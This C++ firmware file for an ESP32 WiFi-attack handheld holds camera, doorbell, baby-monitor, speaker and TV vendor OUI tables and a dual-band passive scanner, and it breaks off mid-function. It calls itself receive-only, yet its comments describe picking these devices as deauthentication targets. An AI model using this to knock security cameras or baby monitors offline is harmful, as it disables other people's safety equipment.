#include "WiFiCameraDetector.h"

#include "configs.h"

// Enable on the original Mini V3 (physical D-pad) OR on any touch board such as
// the Marauder V8, where u_btn..c_btn are provided as touch-zone Switches by
// EternalTouchButtons.cpp.
#if defined(HAS_SCREEN) && ( \
      (defined(HAS_BUTTONS) && (U_BTN >= 0) && (D_BTN >= 0) && \
       (L_BTN >= 0) && (R_BTN >= 0) && (C_BTN >= 0)) \
      || defined(HAS_TOUCH) \
      || (defined(SINGLE_BUTTON_NAV) && (C_BTN >= 0)) )

#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_heap_caps.h>

#include "Display.h"
#include "Switches.h"
#include "NyanBoxInput.h"   // single-button nav + rotation-aware screen metrics

extern Display display_obj;
extern Switches u_btn;
extern Switches d_btn;
extern Switches l_btn;
extern Switches r_btn;
extern Switches c_btn;

namespace WiFiCameraDetector {
namespace {

// This is a receive-only detector. Camera fingerprints were independently
// checked against the IEEE public OUI registry; the feature selection was
// inspired by the MIT-licensed nyanBOX project.
// https://github.com/jbohack/nyanBOX
constexpr uint8_t MAX_RESULTS = 32;
constexpr uint8_t MAX_EUFY_NETWORKS = 8;
#ifdef SINGLE_BUTTON_NAV
constexpr uint8_t VISIBLE_ROWS = 3;   // short 160x80 dongle panel fits ~3 rows
#else
constexpr uint8_t VISIBLE_ROWS = 6;
#endif
constexpr uint16_t CHANNEL_DWELL_MS = 350;
constexpr int16_t HEADER_HEIGHT = 16;
constexpr int16_t ROW_START_Y = 29;
constexpr int16_t ROW_HEIGHT = 14;

enum class CameraVendor : uint8_t {
  Ring,
  Blink,
  Nest,
  Arlo,
  Wyze,
  Reolink,
  Hikvision,
  Dahua,
  Axis,
  Amcrest,
  Eufy,
  Nanit,
  iBaby,
  Sonos,
  Amazon,
  Google,
  Roku,
  Vizio,
  Projector,
  Unknown
};

// Device role a candidate is grouped under. A camera-type population is split
// into three deauth-eligible classes; Listening is a passive recon class only.
// Most OUIs are surveillance cameras, so Camera is the default. Baby monitors
// are derived from their vendor (Nanit/iBaby) or an SSID signature; doorbells
// are derived from an SSID signature because the big brands share camera OUIs.
enum class DeviceClass : uint8_t {
  Camera = 0,
  Doorbell = 1,
  BabyMonitor = 2,
  Listening = 3,
  Tv = 4,
  // Neutral bucket for devices matched only by a broad vendor OUI (Amazon),
  // where the OUI alone does not imply a camera/listening/TV role. Kept out of
  // every class picker; reached only by the vendor-scoped FILTER_AMAZON. An
  // Amazon device whose SSID names it ("echo"/"fire tv") is still routed to
  // Listening/Tv by classify(), so this only holds OUI-only Amazon gear.
  Other = 5,
  // Projectors and wireless-presentation / screen-casting units (Barco
  // ClickShare, Christie, InFocus, wePresent, ScreenBeam, Epson/BenQ/Optoma
  // projectors, Miracast/EZCast dongles). Deauth-eligible; kept out of the
  // camera picker and reached by FILTER_PROJECTOR.
  Projector = 6
};

struct CameraOui {
  uint32_t prefix;
  CameraVendor vendor;
};

struct Detection {
  char address[18];
  char vendor[12];
  char ssid[33];
  char evidence[14];
  uint8_t addressBytes[6];
  uint8_t bssid[6];
  int8_t rssi;
  uint8_t channel;
  uint8_t confidence;
  uint8_t deviceClass;  // DeviceClass value; drives the per-menu class filter
  bool hasBssid;
  uint32_t lastSeen;
};

enum DetectionConfidence : uint8_t {
  CONFIDENCE_LOW = 1,
  CONFIDENCE_MEDIUM = 2,
  CONFIDENCE_HIGH = 3
};

// Only vendor-specific camera prefixes are included. Broad consumer-device
// vendors are intentionally omitted because an OUI alone would create many
// false camera matches.
constexpr CameraOui CAMERA_OUIS[] = {
  {0x54E019, CameraVendor::Ring}, {0x9873C4, CameraVendor::Ring},
  {0x5C475E, CameraVendor::Ring}, {0x9C7613, CameraVendor::Ring},
  {0x343EA4, CameraVendor::Ring}, {0x187F88, CameraVendor::Ring},
  {0x649A63, CameraVendor::Ring}, {0x90486C, CameraVendor::Ring},
  {0x000B7F, CameraVendor::Ring}, {0x74AB93, CameraVendor::Blink},
  {0x641666, CameraVendor::Nest}, {0x18B430, CameraVendor::Nest},
  {0xFC9C98, CameraVendor::Arlo}, {0xA41162, CameraVendor::Arlo},
  {0xD03F27, CameraVendor::Wyze}, {0x80482C, CameraVendor::Wyze},
  {0x7C78B2, CameraVendor::Wyze}, {0x2CAA8E, CameraVendor::Wyze},
  {0xEC71DB, CameraVendor::Reolink},

  {0x0C75D2, CameraVendor::Hikvision}, {0x548C81, CameraVendor::Hikvision},
  {0x244845, CameraVendor::Hikvision}, {0xECC89C, CameraVendor::Hikvision},
  {0x8CE748, CameraVendor::Hikvision}, {0x2428FD, CameraVendor::Hikvision},
  {0xACB92F, CameraVendor::Hikvision}, {0xD4E853, CameraVendor::Hikvision},
  {0x240F9B, CameraVendor::Hikvision}, {0xC06DED, CameraVendor::Hikvision},
  {0x2432AE, CameraVendor::Hikvision}, {0xE0BAAD, CameraVendor::Hikvision},
  {0xE0CA3C, CameraVendor::Hikvision}, {0xDC07F8, CameraVendor::Hikvision},
  {0x64DB8B, CameraVendor::Hikvision}, {0x94E1AC, CameraVendor::Hikvision},
  {0x5803FB, CameraVendor::Hikvision}, {0x4447CC, CameraVendor::Hikvision},
  {0x98DF82, CameraVendor::Hikvision}, {0xC056E3, CameraVendor::Hikvision},
  {0xBCAD28, CameraVendor::Hikvision}, {0x80F5AE, CameraVendor::Hikvision},
  {0xBC2978, CameraVendor::Hikvision}, {0xA42902, CameraVendor::Hikvision},
  {0x188025, CameraVendor::Hikvision}, {0x08CC81, CameraVendor::Hikvision},
  {0xA41437, CameraVendor::Hikvision}, {0xF84DFC, CameraVendor::Hikvision},
  {0x849A40, CameraVendor::Hikvision}, {0xC0517E, CameraVendor::Hikvision},
  {0x2CA59C, CameraVendor::Hikvision}, {0x40ACBF, CameraVendor::Hikvision},
  {0x98F112, CameraVendor::Hikvision}, {0x989DE5, CameraVendor::Hikvision},
  {0x3C1BF8, CameraVendor::Hikvision}, {0x2857BE, CameraVendor::Hikvision},
  {0xACCB51, CameraVendor::Hikvision}, {0x5850ED, CameraVendor::Hikvision},
  {0x1012FB, CameraVendor::Hikvision}, {0x4CF5DC, CameraVendor::Hikvision},
  {0x988B0A, CameraVendor::Hikvision}, {0x807C62, CameraVendor::Hikvision},
  {0xBC9B5E, CameraVendor::Hikvision}, {0x80BEAF, CameraVendor::Hikvision},
  {0x040312, CameraVendor::Hikvision}, {0x1868CB, CameraVendor::Hikvision},
  {0xBCBAC2, CameraVendor::Hikvision}, {0xECA971, CameraVendor::Hikvision},
  {0x4C62DF, CameraVendor::Hikvision}, {0x4419B6, CameraVendor::Hikvision},
  {0xBC5E33, CameraVendor::Hikvision}, {0xFC9FFD, CameraVendor::Hikvision},
  {0xE8A0ED, CameraVendor::Hikvision}, {0x5C345B, CameraVendor::Hikvision},
  {0x4CBD8F, CameraVendor::Hikvision}, {0x24B105, CameraVendor::Hikvision},
  {0x340962, CameraVendor::Hikvision}, {0xA4A459, CameraVendor::Hikvision},
  {0x80489F, CameraVendor::Hikvision}, {0xE0DF13, CameraVendor::Hikvision},
  {0xDCD26A, CameraVendor::Hikvision}, {0x50E538, CameraVendor::Hikvision},
  {0xC42F90, CameraVendor::Hikvision}, {0x54C415, CameraVendor::Hikvision},
  {0xB4A382, CameraVendor::Hikvision}, {0x686DBC, CameraVendor::Hikvision},
  {0xA4D5C2, CameraVendor::Hikvision}, {0xA0FF0C, CameraVendor::Hikvision},
  {0x085411, CameraVendor::Hikvision}, {0x743FC2, CameraVendor::Hikvision},
  {0x08A189, CameraVendor::Hikvision}, {0x44A642, CameraVendor::Hikvision},

  {0x74C929, CameraVendor::Dahua}, {0x6C1C71, CameraVendor::Dahua},
  {0x08EDED, CameraVendor::Dahua}, {0xE02EFE, CameraVendor::Dahua},
  {0x5CF51A, CameraVendor::Dahua}, {0xFC5F49, CameraVendor::Dahua},
  {0x24526A, CameraVendor::Dahua}, {0x9002A9, CameraVendor::Dahua},
  {0xE0508B, CameraVendor::Dahua}, {0xC4AAC4, CameraVendor::Dahua},
  {0xA0BD1D, CameraVendor::Dahua}, {0x9C1463, CameraVendor::Dahua},
  {0xBC325F, CameraVendor::Dahua}, {0x38AF29, CameraVendor::Dahua},
  {0xF8CE07, CameraVendor::Dahua}, {0x8CE9B4, CameraVendor::Dahua},
  {0x14A78B, CameraVendor::Dahua}, {0x4C11BF, CameraVendor::Dahua},
  {0x64FD29, CameraVendor::Dahua}, {0x98F9CC, CameraVendor::Dahua},
  {0xD4430E, CameraVendor::Dahua}, {0xF4B1C2, CameraVendor::Dahua},
  {0x3CE36B, CameraVendor::Dahua}, {0xFCB69D, CameraVendor::Dahua},
  {0xE4246C, CameraVendor::Dahua}, {0xC0395A, CameraVendor::Dahua},
  {0xB44C3B, CameraVendor::Dahua}, {0x3CEF8C, CameraVendor::Dahua},
  {0x30DDAA, CameraVendor::Dahua},

  {0xB8A44F, CameraVendor::Axis}, {0x00408C, CameraVendor::Axis},
  {0xE82725, CameraVendor::Axis}, {0xACCC8E, CameraVendor::Axis},
  {0x00651E, CameraVendor::Amcrest}, {0x9C8ECD, CameraVendor::Amcrest},
  {0xA06032, CameraVendor::Amcrest},

  // Eufy is an Anker brand. These five MA-L assignments are registered by
  // IEEE to Smart Innovation LLC and are used by Eufy cameras/HomeBase units.
  // An OUI-only result remains a candidate because other Eufy product classes
  // can share the same assignments. A hidden AP or a client linked to one is
  // reported with stronger evidence below.
  {0x8C8580, CameraVendor::Eufy}, {0x0417B6, CameraVendor::Eufy},
  {0x102CB1, CameraVendor::Eufy}, {0x90BFD9, CameraVendor::Eufy},
  {0x2C8D48, CameraVendor::Eufy},

  // WiFi (802.11) baby monitors with vendor-specific IEEE assignments. These
  // two are the only modern baby-monitor brands with a clean, dedicated OUI;
  // other brands (Owlet, Momcozy, Cubo, Miku, Eufy-baby) share chipset-vendor
  // or parent-brand assignments and cannot be split out by MAC alone, so they
  // are not listed here to avoid false baby-monitor matches. They are classed
  // as baby monitors via vendorClass() below.
  {0x44EA54, CameraVendor::Nanit},   // UDISENSE DBA NANIT
  {0xB8B94E, CameraVendor::iBaby},   // Shenzhen iBaby Labs

  // Sonos speakers: dedicated vendor OUIs, so a match reliably means a Sonos
  // device (the "listening" class). Not every Sonos model has a microphone --
  // One/Beam/Arc/Era/Move/Roam do, older Play:x do not -- but the OUI alone is
  // a solid device-class signal. Google Nest is intentionally NOT listed by
  // OUI: its prefixes are shared across the whole product line (Chromecast,
  // Pixel, thermostats), so an OUI-only match would misfire; it is detected via
  // SSID signatures. Amazon IS listed by OUI (far below) but only for the
  // vendor-scoped Amazon-devices mode -- it maps to the neutral Other class, so
  // it never lands in this Listening picker by OUI alone.
  {0x000E58, CameraVendor::Sonos}, {0x347E5C, CameraVendor::Sonos},
  {0x38420B, CameraVendor::Sonos}, {0x48A6B8, CameraVendor::Sonos},
  {0x542A1B, CameraVendor::Sonos}, {0x5CAAFD, CameraVendor::Sonos},
  {0x74CA60, CameraVendor::Sonos}, {0x7828CA, CameraVendor::Sonos},
  {0x804AF2, CameraVendor::Sonos}, {0x949F3E, CameraVendor::Sonos},
  {0xB8E937, CameraVendor::Sonos}, {0xC43875, CameraVendor::Sonos},
  {0xF0F6C1, CameraVendor::Sonos}, {0xF85C24, CameraVendor::Sonos},

  // Smart TVs / streaming devices (the "Tv" class). Roku and Vizio have
  // dedicated vendor OUIs, so a match reliably means that brand's TV/streamer.
  // Google Chromecast and Apple TV are NOT listed by OUI -- their prefixes are
  // shared across each maker's whole product line (or, for Apple, with every
  // iPhone/Mac) -- so they are detected via SSID signatures in classify()
  // instead, never by a blanket OUI match. Amazon Fire TV is reachable by OUI
  // only through the vendor-scoped Amazon-devices mode (Amazon maps to the
  // neutral Other class, so a Fire TV never enters this TV picker by OUI alone;
  // a "fire tv" SSID still routes it here via classify()).
  {0x000D4B, CameraVendor::Roku}, {0xB0A737, CameraVendor::Roku},
  {0x306A4F, CameraVendor::Roku}, {0x6092C8, CameraVendor::Roku},
  {0x345E08, CameraVendor::Roku}, {0x5006F5, CameraVendor::Roku},
  {0xEC9B75, CameraVendor::Roku}, {0xB0EE7B, CameraVendor::Roku},
  {0x88DEA9, CameraVendor::Roku}, {0x080581, CameraVendor::Roku},
  {0xD4BEDC, CameraVendor::Roku}, {0x544EF0, CameraVendor::Roku},

  {0x00199D, CameraVendor::Vizio}, {0x006B9E, CameraVendor::Vizio},
  {0x00BD3E, CameraVendor::Vizio}, {0x0C8B7D, CameraVendor::Vizio},
  {0x14C67D, CameraVendor::Vizio}, {0x201BA5, CameraVendor::Vizio},
  {0x24EE5D, CameraVendor::Vizio}, {0x2C641F, CameraVendor::Vizio},
  {0x3C9BD6, CameraVendor::Vizio}, {0x80051F, CameraVendor::Vizio},
  {0xA06A44, CameraVendor::Vizio}, {0xA48D3B, CameraVendor::Vizio},
  {0xC41CFF, CameraVendor::Vizio}, {0xCC95D7, CameraVendor::Vizio},
  {0xE838A0, CameraVendor::Vizio}, {0xF04FE0, CameraVendor::Vizio},

  // Projectors & wireless-presentation systems. Only vendors whose WiFi OUI is
  // dedicated to pro-AV / presentation gear (verified against the IEEE MA-L
  // registry) -- so a MAC match means "a projector / presentation unit", not a
  // printer or monitor. Mixed-use makers whose OUIs are dominated by other
  // product lines (Epson = printers, generic casting dongles) are matched by
  // SSID signature in classify() instead, never by blanket OUI. Actiontec is
  // deliberately excluded (its OUIs are mostly ISP routers/gateways); only its
  // spun-off ScreenBeam assignment is clean.
  {0x0004A5, CameraVendor::Projector}, {0x000D0A, CameraVendor::Projector},  // Barco (NV / Projection Systems -- ClickShare)
  {0x000063, CameraVendor::Projector},                                       // Barco Control Rooms
  {0x001AD7, CameraVendor::Projector},                                       // Christie Digital Systems
  {0x00E047, CameraVendor::Projector},                                       // InFocus
  {0x4022ED, CameraVendor::Projector},                                       // Digital Projection Ltd
  {0x00125F, CameraVendor::Projector},                                       // AWIND (wePresent / WiPG OEM)
  {0xD4475A, CameraVendor::Projector},                                       // ScreenBeam (Miracast receivers)
  {0x8065E9, CameraVendor::Projector},                                       // BenQ (projectors / InstaShow)
  {0x000B14, CameraVendor::Projector},                                       // ViewSonic (projectors / smart displays)

  // Amazon Technologies Inc. -- the full set of IEEE MA-L assignments (pulled
  // from the IEEE OUI registry). Unlike the camera/Sonos/Roku/Vizio blocks
  // above, these prefixes are shared across Amazon's whole product line (Echo,
  // Fire TV, Kindle, Fire tablets), so a match means "an Amazon device", not a
  // specific role. vendorClass() maps Amazon to the neutral Other class so these
  // never pollute the camera/listening/TV pickers; they are reached only by the
  // dedicated Amazon-devices mode (FILTER_AMAZON), which is vendor-scoped by
  // design and whose collateral (hitting all your Amazon gear) is the intent.
  {0x007147, CameraVendor::Amazon},  {0x008621, CameraVendor::Amazon},  {0x00BB3A, CameraVendor::Amazon},  {0x00F361, CameraVendor::Amazon},
  {0x00FC8B, CameraVendor::Amazon},  {0x0812A5, CameraVendor::Amazon},  {0x0857FB, CameraVendor::Amazon},  {0x086AE5, CameraVendor::Amazon},
  {0x087B0F, CameraVendor::Amazon},  {0x087C39, CameraVendor::Amazon},  {0x08849D, CameraVendor::Amazon},  {0x089115, CameraVendor::Amazon},
  {0x0891A3, CameraVendor::Amazon},  {0x08A6BC, CameraVendor::Amazon},  {0x08C224, CameraVendor::Amazon},  {0x0C43F9, CameraVendor::Amazon},
  {0x0C47C9, CameraVendor::Amazon},  {0x0CDC91, CameraVendor::Amazon},  {0x0CEE99, CameraVendor::Amazon},  {0x1009F9, CameraVendor::Amazon},
  {0x109693, CameraVendor::Amazon},  {0x10AE60, CameraVendor::Amazon},  {0x10BF67, CameraVendor::Amazon},  {0x10CE02, CameraVendor::Amazon},
  {0x140AC5, CameraVendor::Amazon},  {0x149138, CameraVendor::Amazon},  {0x180B1B, CameraVendor::Amazon},  {0x1848BE, CameraVendor::Amazon},
  {0x18742E, CameraVendor::Amazon},  {0x1C12B0, CameraVendor::Amazon},  {0x1C4D66, CameraVendor::Amazon},  {0x1C93C4, CameraVendor::Amazon},
  {0x1CFE2B, CameraVendor::Amazon},  {0x2010B1, CameraVendor::Amazon},  {0x20A171, CameraVendor::Amazon},  {0x20BEB8, CameraVendor::Amazon},
  {0x20D476, CameraVendor::Amazon},  {0x20FE00, CameraVendor::Amazon},  {0x244CE3, CameraVendor::Amazon},  {0x24CE33, CameraVendor::Amazon},
  {0x2824C9, CameraVendor::Amazon},  {0x2873F6, CameraVendor::Amazon},  {0x28EF01, CameraVendor::Amazon},  {0x2C71FF, CameraVendor::Amazon},
  {0x304D1F, CameraVendor::Amazon},  {0x3425BE, CameraVendor::Amazon},  {0x34AFB3, CameraVendor::Amazon},  {0x34D270, CameraVendor::Amazon},
  {0x386FF4, CameraVendor::Amazon},  {0x38F73D, CameraVendor::Amazon},  {0x3C5CC4, CameraVendor::Amazon},  {0x3CE441, CameraVendor::Amazon},
  {0x4089C6, CameraVendor::Amazon},  {0x40A2DB, CameraVendor::Amazon},  {0x40A9CF, CameraVendor::Amazon},  {0x40B4CD, CameraVendor::Amazon},
  {0x40F6BC, CameraVendor::Amazon},  {0x440049, CameraVendor::Amazon},  {0x443D54, CameraVendor::Amazon},  {0x444201, CameraVendor::Amazon},
  {0x44650D, CameraVendor::Amazon},  {0x446D7F, CameraVendor::Amazon},  {0x447B45, CameraVendor::Amazon},  {0x44B4B2, CameraVendor::Amazon},
  {0x44D5CC, CameraVendor::Amazon},  {0x4843DD, CameraVendor::Amazon},  {0x485F2D, CameraVendor::Amazon},  {0x48785E, CameraVendor::Amazon},
  {0x48B423, CameraVendor::Amazon},  {0x4C1744, CameraVendor::Amazon},  {0x4C53FD, CameraVendor::Amazon},  {0x4C60AD, CameraVendor::Amazon},
  {0x4CEFC0, CameraVendor::Amazon},  {0x5007C3, CameraVendor::Amazon},  {0x50995A, CameraVendor::Amazon},  {0x50D45C, CameraVendor::Amazon},
  {0x50DCE7, CameraVendor::Amazon},  {0x50F5DA, CameraVendor::Amazon},  {0x542B1C, CameraVendor::Amazon},  {0x580987, CameraVendor::Amazon},
  {0x589A3E, CameraVendor::Amazon},  {0x58A8E8, CameraVendor::Amazon},  {0x58E488, CameraVendor::Amazon},  {0x5C8B6B, CameraVendor::Amazon},
  {0x64C9F1, CameraVendor::Amazon},  {0x64CDC2, CameraVendor::Amazon},  {0x680125, CameraVendor::Amazon},  {0x6813F3, CameraVendor::Amazon},
  {0x6837E9, CameraVendor::Amazon},  {0x6854FD, CameraVendor::Amazon},  {0x689A87, CameraVendor::Amazon},  {0x689FD4, CameraVendor::Amazon},
  {0x68B691, CameraVendor::Amazon},  {0x68DBF5, CameraVendor::Amazon},  {0x68F63B, CameraVendor::Amazon},  {0x6C0C9A, CameraVendor::Amazon},
  {0x6C55B1, CameraVendor::Amazon},  {0x6C5697, CameraVendor::Amazon},  {0x6C688A, CameraVendor::Amazon},  {0x6C999D, CameraVendor::Amazon},
  {0x7070AA, CameraVendor::Amazon},  {0x7458F3, CameraVendor::Amazon},  {0x747548, CameraVendor::Amazon},  {0x74A7EA, CameraVendor::Amazon},
  {0x74C246, CameraVendor::Amazon},  {0x74D423, CameraVendor::Amazon},  {0x74D637, CameraVendor::Amazon},  {0x74E20C, CameraVendor::Amazon},
  {0x74ECB2, CameraVendor::Amazon},  {0x786C84, CameraVendor::Amazon},  {0x78A03F, CameraVendor::Amazon},  {0x78E103, CameraVendor::Amazon},
  {0x7C6166, CameraVendor::Amazon},  {0x7C6305, CameraVendor::Amazon},  {0x7CD566, CameraVendor::Amazon},  {0x7CEDC6, CameraVendor::Amazon},
  {0x800CF9, CameraVendor::Amazon},  {0x806D71, CameraVendor::Amazon},  {0x80A63C, CameraVendor::Amazon},  {0x842859, CameraVendor::Amazon},
  {0x844880, CameraVendor::Amazon},  {0x84D6D0, CameraVendor::Amazon},  {0x8829BF, CameraVendor::Amazon},  {0x8871E5, CameraVendor::Amazon},
  {0x8C1952, CameraVendor::Amazon},  {0x8C2A85, CameraVendor::Amazon},  {0x8C4EBB, CameraVendor::Amazon},  {0x901195, CameraVendor::Amazon},
  {0x90235B, CameraVendor::Amazon},  {0x90395F, CameraVendor::Amazon},  {0x90A822, CameraVendor::Amazon},  {0x90F82E, CameraVendor::Amazon},
  {0x943A91, CameraVendor::Amazon},  {0x945915, CameraVendor::Amazon},  {0x945AFC, CameraVendor::Amazon},  {0x948580, CameraVendor::Amazon},
  {0x98226E, CameraVendor::Amazon},  {0x98CCF3, CameraVendor::Amazon},  {0x9CC8E9, CameraVendor::Amazon},  {0xA002DC, CameraVendor::Amazon},
  {0xA0D0DC, CameraVendor::Amazon},  {0xA0D2B1, CameraVendor::Amazon},  {0xA402B7, CameraVendor::Amazon},  {0xA40801, CameraVendor::Amazon},
  {0xA8CA77, CameraVendor::Amazon},  {0xA8E621, CameraVendor::Amazon},  {0xAC416A, CameraVendor::Amazon},  {0xAC63BE, CameraVendor::Amazon},
  {0xACCCFC, CameraVendor::Amazon},  {0xB0739C, CameraVendor::Amazon},  {0xB08BA8, CameraVendor::Amazon},  {0xB0CFCB, CameraVendor::Amazon},
  {0xB0F7C4, CameraVendor::Amazon},  {0xB0FC0D, CameraVendor::Amazon},  {0xB4107A, CameraVendor::Amazon},  {0xB47C9C, CameraVendor::Amazon},
  {0xB4B742, CameraVendor::Amazon},  {0xB4E454, CameraVendor::Amazon},  {0xB85F98, CameraVendor::Amazon},  {0xB8FE96, CameraVendor::Amazon},
  {0xBCD810, CameraVendor::Amazon},  {0xC00195, CameraVendor::Amazon},  {0xC08D51, CameraVendor::Amazon},  {0xC091B9, CameraVendor::Amazon},
  {0xC095CF, CameraVendor::Amazon},  {0xC49500, CameraVendor::Amazon},  {0xC4969F, CameraVendor::Amazon},  {0xC86C3D, CameraVendor::Amazon},
  {0xC8C9B2, CameraVendor::Amazon},  {0xCC2293, CameraVendor::Amazon},  {0xCC9EA2, CameraVendor::Amazon},  {0xCCAFE3, CameraVendor::Amazon},
  {0xCCF735, CameraVendor::Amazon},  {0xD4910F, CameraVendor::Amazon},  {0xD8BE65, CameraVendor::Amazon},  {0xD8FBD6, CameraVendor::Amazon},
  {0xDC54D7, CameraVendor::Amazon},  {0xDC91BF, CameraVendor::Amazon},  {0xDCA0D0, CameraVendor::Amazon},  {0xE0CB1D, CameraVendor::Amazon},
  {0xE0F728, CameraVendor::Amazon},  {0xE84C4A, CameraVendor::Amazon},  {0xE8D87E, CameraVendor::Amazon},  {0xEC0DE4, CameraVendor::Amazon},
  {0xEC2BEB, CameraVendor::Amazon},  {0xEC315F, CameraVendor::Amazon},  {0xEC8AC4, CameraVendor::Amazon},  {0xECA138, CameraVendor::Amazon},
  {0xF0272D, CameraVendor::Amazon},  {0xF02F9E, CameraVendor::Amazon},  {0xF04F7C, CameraVendor::Amazon},  {0xF08173, CameraVendor::Amazon},
  {0xF0A225, CameraVendor::Amazon},  {0xF0D2F1, CameraVendor::Amazon},  {0xF0F0A4, CameraVendor::Amazon},  {0xF4032A, CameraVendor::Amazon},
  {0xF854B8, CameraVendor::Amazon},  {0xF8FCE1, CameraVendor::Amazon},  {0xFC0F76, CameraVendor::Amazon},  {0xFC492D, CameraVendor::Amazon},
  {0xFC65DE, CameraVendor::Amazon},  {0xFCA183, CameraVendor::Amazon},  {0xFCA667, CameraVendor::Amazon},  {0xFCD749, CameraVendor::Amazon},
  {0xFCE9D8, CameraVendor::Amazon}
};

// Allocated in PSRAM on first use (see ensureBuffers()) instead of internal
// .bss, so this feature does not permanently hold the scarce internal SRAM that
// esp_wifi_init() needs after a Bluetooth session. UI rendering and target
// selection are synchronous on the Arduino loop task; reuse one snapshot so
// nested draw calls do not place two Detection arrays on the loop-task stack.
Detection* results = nullptr;
Detection* uiSnapshot = nullptr;
uint8_t resultCount = 0;
uint8_t eufyNetworks[MAX_EUFY_NETWORKS][6]{};
uint8_t eufyNetworkCount = 0;
volatile uint32_t resultRevision = 0;
volatile uint8_t scanChannel = 1;

// Beacon-sourced access-point table. Built from EVERY beacon / probe-response
// heard during the passive sweep (not just camera-brand SSIDs), keyed by BSSID.
// It lets a detected client be resolved to its AP's REAL operating channel --
// taken from the beacon's DS Parameter Set, not the overlap-leaked RX channel --
// and its network name. This is what makes a per-device deauth follow the same
// rules as targeted deauth: authoritative BSSID + channel + SSID. Kept separate
// from results[] so neighbouring APs never flood the on-screen candidate list.
struct ApInfo {
  uint8_t bssid[6];
  uint8_t channel;
  char ssid[20];
};
constexpr uint8_t MAX_AP_INFO = 64;
ApInfo apInfoTable[MAX_AP_INFO];
uint8_t apInfoCount = 0;

// Dual-band passive-scan hop set: 2.4 GHz 1-14 plus the non-DFS 5 GHz channels
// consumer gear actually uses (UNII-1 36-48 and UNII-3 149-177). The old scan
// only hopped 1-11, so a 5 GHz camera / TV was never heard ("it never jumps to
// 5 GHz"). The DFS block (52-144) is omitted: dwelling there roughly doubled
// the sweep time and did NOT surface the operator's own gear in testing, so it
// was not the cause of "my own devices never show". Kept trimmed for speed.
// advanceScanChannel() walks this table so both bands are swept.
const uint8_t SCAN_CHANNELS[] = {
  1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14,
  36, 40, 44, 48,
  149, 153, 157, 161, 165, 169, 173, 177};
const uint8_t SCAN_CHANNELS_COUNT =
    sizeof(SCAN_CHANNELS) / sizeof(SCAN_CHANNELS[0]);
uint8_t scanChannelIdx = 0;

// Advance to the next channel in the dual-band set and tune the radio to it.
// Returns the channel now selected (for the on-screen "Ch:" readout).
inline uint8_t advanceScanChannel() {
  scanChannelIdx = (scanChannelIdx + 1) % SCAN_CHANNELS_COUNT;
  scanChannel = SCAN_CHANNELS[scanChannelIdx];
  esp_wifi_set_channel(scanChannel, WIFI_SECOND_CHAN_NONE);
  return scanChannel;
}

// Active class filter + header title for the current detector session. Set once
// at the top of run()/selectDeauthTarget() via applyFilter(); the promiscuous
// store stays unfiltered so a single passive scan can back every menu, and only
// the UI snapshot is narrowed to the requested class.
uint8_t activeFilter = FILTER_CAMERAS_ALL;
char activeTitle[20] = "CAMERA CANDIDATES";

// Allocate the result/snapshot stores in PSRAM on first use (idempotent).
// Detection is a POD zeroed on reset/insert, so zero-init is correct. Must be
// called before any access and outside any portENTER_CRITICAL section.
bool ensureBuffers() {
  if (results && uiSnapshot) return true;
  auto alloc = []() -> Detection* {
    void* mem = heap_caps_malloc(sizeof(Detection) * MAX_RESULTS, MALLOC_CAP_SPIRAM);
    if (!mem) mem = heap_caps_malloc(sizeof(Detection) * MAX_RESULTS, MALLOC_CAP_8BIT);
    if (!mem) return nullptr;
    memset(mem, 0, sizeof(Detection) * MAX_RESULTS);
    return static_cast<Detection*>(mem);
  };
  if (!results) results = alloc();
  if (!uiSnapshot) uiSnapshot = alloc();
  return results && uiSnapshot;
}
portMUX_TYPE resultMux = portMUX_INITIALIZER_UNLOCKED;

const char* vendorName(CameraVendor vendor) {
  switch (vendor) {
    case CameraVendor::Ring: return "Ring";
    case CameraVendor::Blink: return "Blink";
    case CameraVendor::Nest: return "Nest";
    case CameraVendor::Arlo: return "Arlo";
    case CameraVendor::Wyze: return "Wyze";
    case CameraVendor::Reolink: return "Reolink";
    case CameraVendor::Hikvision: return "Hikvision";
    case CameraVendor::Dahua: return "Dahua";
    case CameraVendor::Axis: return "Axis";
    case CameraVendor::Amcrest: return "Amcrest";
    case CameraVendor::Eufy: return "Eufy";
    case CameraVendor::Nanit: return "Nanit";
    case CameraVendor::iBaby: return "iBaby";
    case CameraVendor::Sonos: return "Sonos";
    case CameraVendor::Amazon: return "Amazon";
    case CameraVendor::Google: return "Google";
    case CameraVendor::Roku: return "Roku";
    case CameraVendor::Vizio: return "Vizio";
    case CameraVendor::Projector: return "Projector";
    case CameraVendor::Unknown: return "Device";   // Any-Device (FILTER_ALL) rows
    default: return "Camera";
  }
}

// The intrinsic device class implied by a vendor alone, before any SSID signal.
// Dedicated baby-monitor brands (Nanit/iBaby) and smart-speaker brands
// (Sonos/Amazon/Google) map to their class; every surveillance-camera vendor
// stays Camera (doorbell refinement from an SSID happens in classify()).
DeviceClass vendorClass(CameraVendor vendor) {
  switch (vendor) {
    case CameraVendor::Nanit:
    case CameraVendor::iBaby:
      return DeviceClass::BabyMonitor;
    case CameraVendor::Sonos:
      // Always-listening / microphone-equipped class. Sonos arrives here via a
      // dedicated OUI. Google maps to Listening too but only ever arrives via an
      // SSID signature (not in the OUI table), so this never fires on a
      // Chromecast or Pixel by its shared manufacturer OUI -- classify() routes
      // a "chromecast"/"google home" SSID to the right class instead.
    case CameraVendor::Google:
      return DeviceClass::Listening;
    case CameraVendor::Amazon:
      // Amazon IS in the OUI table (for the dedicated Amazon-devices mode), but
      // the OUI is shared across Echo, Fire TV, Kindle, and tablets, so an
      // OUI-only Amazon hit gets the neutral Other class -- it stays out of the
      // Listening/TV pickers and is reached only by FILTER_AMAZON. An Amazon
      // SSID ("echo"/"fire tv") still refines the class in classify().
      return DeviceClass::Other;
    case CameraVendor::Roku:
    case CameraVendor::Vizio:
      return DeviceClass::Tv;
    case CameraVendor::Projector:
      // Dedicated projector / wireless-presentation OUIs (Barco, Christie,
      // InFocus, wePresent/AWIND, ScreenBeam, etc.) imply a projector directly.
      return DeviceClass::Projector;
    default:
      return DeviceClass::Camera;
  }
}

// Final device class for a candidate given its vendor and (optional) SSID. An
// SSID naming "doorbell" or a baby-monitor token is a strong role signal that
// refines the vendor-only guess, because the big camera brands reuse one OUI
// pool across cameras and doorbells.
DeviceClass classify(CameraVendor vendor, const char* ssid) {
  DeviceClass cls = vendorClass(vendor);
  if (ssid && ssid[0] != '\0') {
    char lower[33]{};
    size_t index = 0;
    for (; index < sizeof(lower) - 1 && ssid[index] != '\0'; index++)
